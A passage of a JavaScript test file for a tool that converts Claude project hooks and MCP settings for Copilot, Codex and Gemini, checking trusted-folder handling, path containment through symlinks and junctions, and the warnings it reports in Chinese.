  assert.deepStrictEqual(writtenHooks(d.gh), written);
  assert.strictEqual(saidOf(r, 'twice').length + saidOf(r, 'unmeasured').length, 0);
  assert.strictEqual(saidOf(r, 'unknown').length, 10, r.degraded.filter((x) => OWN_SAID.test(x)).join(' | '));
});

test('copilot: a private hook kept out of a hooks file git can see is not said to run twice - Copilot\'s own run is the only one left', () => {
  const { home, proj, gh } = ownProject({ Stop: hk('echo stop') },
    { Stop: hk('echo local-stop'), PreCompact: hk('echo local-compact'), UserPromptSubmit: hk('echo local-ups') });
  copilotConfig(home, { trustedFolders: [proj] });
  require('child_process').execFileSync('git', ['init', '-q'], { cwd: proj });
  // out of git's sight (the board keeps the file out itself): everything is written, everything runs twice
  let r = P.syncPortability(home, proj, { provider: 'copilot' });
  assert.deepStrictEqual(writtenHooks(gh), ['agentStop echo local-stop', 'agentStop echo stop', 'preCompact echo local-compact']);
  assert.deepStrictEqual(saidOf(r, 'twice'), ['hook 專案 settings Stop', 'hook 專案本機 settings Stop', 'hook 專案本機 settings UserPromptSubmit'].sort());
  assert.deepStrictEqual(saidOf(r, 'unmeasured'), ['hook 專案本機 settings PreCompact']);
  assert.deepStrictEqual(saidOf(r, 'unwritten'), []);
  // the project's .gitignore brings the file back: the private hooks are not written into it
  mk(path.join(proj, '.gitignore'), '!*.json\n!.github/**\n.claude/\n');
  r = P.syncPortability(home, proj, { provider: 'copilot' });
  assert.deepStrictEqual(writtenHooks(gh), ['agentStop echo stop'], 'the project\'s own hook only');
  assert.deepStrictEqual(saidOf(r, 'twice'), ['hook 專案 settings Stop', 'hook 專案本機 settings UserPromptSubmit'].sort(),
    'the project\'s hook still runs twice; the private UserPromptSubmit is fired by the board, which needs no file');
  assert.deepStrictEqual(saidOf(r, 'unwritten'), ['hook 專案本機 settings Stop'], 'the private Stop: Copilot\'s own run, and no copy');
  assert.deepStrictEqual(saidOf(r, 'unmeasured'), [], 'nothing is said of a second run that cannot happen');
  // the same lines, asked twice: nothing more is taken out
  const lines = ['hook 專案本機 settings Stop：' + P.COPILOT_OWN_WORDS.twice, 'hook 專案 settings Stop：' + P.COPILOT_OWN_WORDS.twice, 'hook 專案本機 settings PreCompact：' + P.COPILOT_OWN_WORDS.unknown, 'something else'];
  P.copilotOwnUnwritten(lines); P.copilotOwnUnwritten(lines);
  assert.deepStrictEqual(lines, ['hook 專案本機 settings Stop：' + P.COPILOT_OWN_WORDS.unwritten, 'hook 專案 settings Stop：' + P.COPILOT_OWN_WORDS.twice, 'something else']);
});

test('underFolder: by where the folders really are - a drive\'s root, a junction or symlink either way; a folder beside it with a longer name is not under it', () => {
  const root = tmp(), real = path.join(root, 'RealProj'), link = path.join(root, 'linkproj');
  fs.mkdirSync(path.join(real, 'sub', '..odd'), { recursive: true });
  fs.mkdirSync(path.join(root, 'RealProj-2'), { recursive: true });
  fs.symlinkSync(real, link, 'junction');   // (a junction on Windows - no rights needed; a symlink elsewhere)
  assert.strictEqual(P.underFolder(real, real), true);
  assert.strictEqual(P.underFolder(real, path.join(real, 'sub')), true);
  assert.strictEqual(P.underFolder(path.join(real, 'sub'), path.join(real, 'sub', '..odd')), true, 'a name that starts with two dots is still a folder under it');
  assert.strictEqual(P.underFolder(path.join(real, 'sub'), real), false, 'the folder above is not under');
  assert.strictEqual(P.underFolder(real, path.join(root, 'RealProj-2')), false, 'a longer name beside it');
  assert.strictEqual(P.underFolder(path.parse(real).root, path.join(real, 'sub')), true, 'the root is above everything on it');
  assert.strictEqual(P.underFolder(real, link), true, 'opened through the link, the real path listed');
  assert.strictEqual(P.underFolder(link, real), true, 'and the other way round');
  assert.strictEqual(P.underFolder(real, path.join(link, 'sub')), true);
  assert.strictEqual(P.underFolder(real + path.sep, real), true, 'a separator at the end');
  assert.strictEqual(P.underFolder(path.join(root, 'not-there'), real), false);
  if (process.platform === 'win32') {
    assert.strictEqual(P.underFolder(real.toUpperCase(), path.join(real, 'sub')), true, 'another case');
    assert.strictEqual(P.underFolder(real.split(path.sep).join('/'), real), true, 'forward slashes');
    const other = real[0].toLowerCase() === 'c' ? 'D:\\' : 'C:\\';
    assert.strictEqual(P.underFolder(other, real), false, 'another drive');
  }
  // and Copilot's list is read with it
  const home = tmp();
  for (const [list, cwd, want] of [[[path.parse(real).root], real, true], [[real], link, true], [[link], path.join(real, 'sub'), true], [[path.join(root, 'RealProj-2')], real, false], [[path.join(real, 'sub')], real, false]]) {
    copilotConfig(home, { trustedFolders: list });
    assert.strictEqual(P.copilotTrusts(home, cwd), want, JSON.stringify(list) + ' / ' + cwd);
  }
});

test('copilotOwnSay and boardFires: the one rule for what is said of a project hook on Copilot, with the board\'s own copy there and not', () => {
  const W = P.COPILOT_OWN_WORDS;
  assert.deepStrictEqual(['twice', 'unmeasured', 'unknown', ''].map((own) => P.copilotOwnSay(own, true)), [W.twice, W.unmeasured, W.unknown, '']);
  assert.deepStrictEqual(['twice', 'unmeasured', 'unknown', ''].map((own) => P.copilotOwnSay(own, false)), [W.unwritten, '', '', ''], 'no copy: only what is known to run is said');
  const fired = (p) => Object.keys(P.HOOK_EVENTS).filter((e) => P.boardFires(e, p)).sort();
  assert.deepStrictEqual(fired('copilot'), ['PostToolUseFailure', 'UserPromptSubmit']);
  assert.deepStrictEqual(fired('codex'), ['Notification', 'PostToolUseFailure']);
  assert.deepStrictEqual(fired('gemini'), ['PostToolUseFailure']);
  // what the board fires is what the converter does not write: no provider's own name for the event in the hooks file
  for (const p of ['codex', 'gemini']) for (const e of fired(p)) assert.ok(!P.HOOK_EVENTS[e][p], p + ' ' + e);
  assert.strictEqual(P.copilotMcpTrustLine(true), '');
  assert.match(P.copilotMcpTrustLine(false), /要先信任過才載入/);
  assert.match(P.copilotMcpTrustLine(null), /不知道這個資料夾信任了沒/);
});

test('copilot: a .mcp.json at the repository\'s root, read by Copilot from a folder under it - listed only while the folder is not known to be trusted', () => {
  const home = tmp(), repo = tmp(), proj = path.join(repo, 'work');
  mk(path.join(proj, 'CLAUDE.md'), '# p\n');
  mk(path.join(repo, '.mcp.json'), JSON.stringify({ mcpServers: { above: { command: 'node', args: ['x.js'] } } }));
  require('child_process').execFileSync('git', ['init', '-q'], { cwd: repo });
  const line = (r) => r.degraded.filter((x) => /^MCP 上層（.*「above」→ Copilot：Copilot 自己會從工作資料夾往上讀到 repo 根目錄的 \.mcp\.json（不用轉）/.test(x));
  let got = line(P.syncPortability(home, proj, { provider: 'copilot' }));
  assert.ok(got.length === 1 && /，但資料夾要先信任過才載入$/.test(got[0]), got.join(' | '));
  copilotConfig(home, { trustedFolders: [repo] });
  assert.deepStrictEqual(line(P.syncPortability(home, proj, { provider: 'copilot' })), [], 'trusted (from the folder above): nothing is different');
  copilotConfig(home, 'not json');
  got = line(P.syncPortability(home, proj, { provider: 'copilot' }));
  assert.ok(got.length === 1 && /不知道這個資料夾信任了沒$/.test(got[0]), got.join(' | '));
});
